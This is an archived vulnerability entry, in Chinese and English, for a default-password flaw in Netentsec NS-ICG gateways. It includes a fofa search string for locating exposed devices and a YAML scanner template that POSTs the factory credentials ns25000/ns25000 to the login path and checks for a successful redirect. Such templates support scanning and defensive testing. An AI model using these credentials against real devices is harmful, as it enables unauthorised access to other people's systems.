---
title: 'ns-icg-default-password: NS-ICG Default Password'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ns-icg-default-password
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/ns-icg-default-password.yaml
biupoc_url: https://poc.biu.life/ti/_ja0Y0lfKfg9oOOu9kHjszkXD9r_iuAmJRc2ZirKIW5wqb4i1CR5vrGk79mgKuRrsgybpDj_Q--hYp9oqPM
references:
- https://s4e.io/tools/netentsec-ns-icg-default-login-scanner
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/nsicg/nsicg-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/netentsec-ns-icg-default-login_25854
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/nsicg/nsicg-default-login.yaml
- https://www.netentsec.com/en/index.php?m=content&c=index&a=lists&catid=15
- https://wk.baidu.com/view/fe497541be1e650e52ea9948
---

# ns-icg-default-password: NS-ICG Default Password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_ja0Y0lfKfg9oOOu9kHjszkXD9r_iuAmJRc2ZirKIW5wqb4i1CR5vrGk79mgKuRrsgybpDj_Q--hYp9oqPM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ns-icg-default-password
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Netentsec NS-ICG contains a default login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.fofa: "NS-ICG"

## PoC

```yaml
id: ns-icg-default-password

info:
  name: NS-ICG Default Password
  author: pikpikcu
  severity: high
  verified: true
  description: |-
    Netentsec NS-ICG contains a default login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.
    fofa: "NS-ICG"
  reference:
    - https://www.cnvd.org.cn/flaw/show/CNVD-2016-08603
  tags: nsicg,default-login
  created: 2023/06/17

rules:
  r0:
    request:
      method: POST
      path: /user/login/login
      body: usrname=ns25000&pass=ns25000&signinfo=&ukey_user_flag=0&SlotSerialNumber=&agree=
    expression: response.status == 302 && response.raw_header.bcontains(b'/user/main/')
expression: r0()
```

独立文件：[`pocs/2025/2025_ns-icg-default-password-ns-icg-default-password.yaml`](../../pocs/2025/2025_ns-icg-default-password-ns-icg-default-password.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/ns-icg-default-password.yaml
- https://s4e.io/tools/netentsec-ns-icg-default-login-scanner
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/nsicg/nsicg-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/netentsec-ns-icg-default-login_25854
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/nsicg/nsicg-default-login.yaml
- https://www.netentsec.com/en/index.php?m=content&c=index&a=lists&catid=15
- https://wk.baidu.com/view/fe497541be1e650e52ea9948
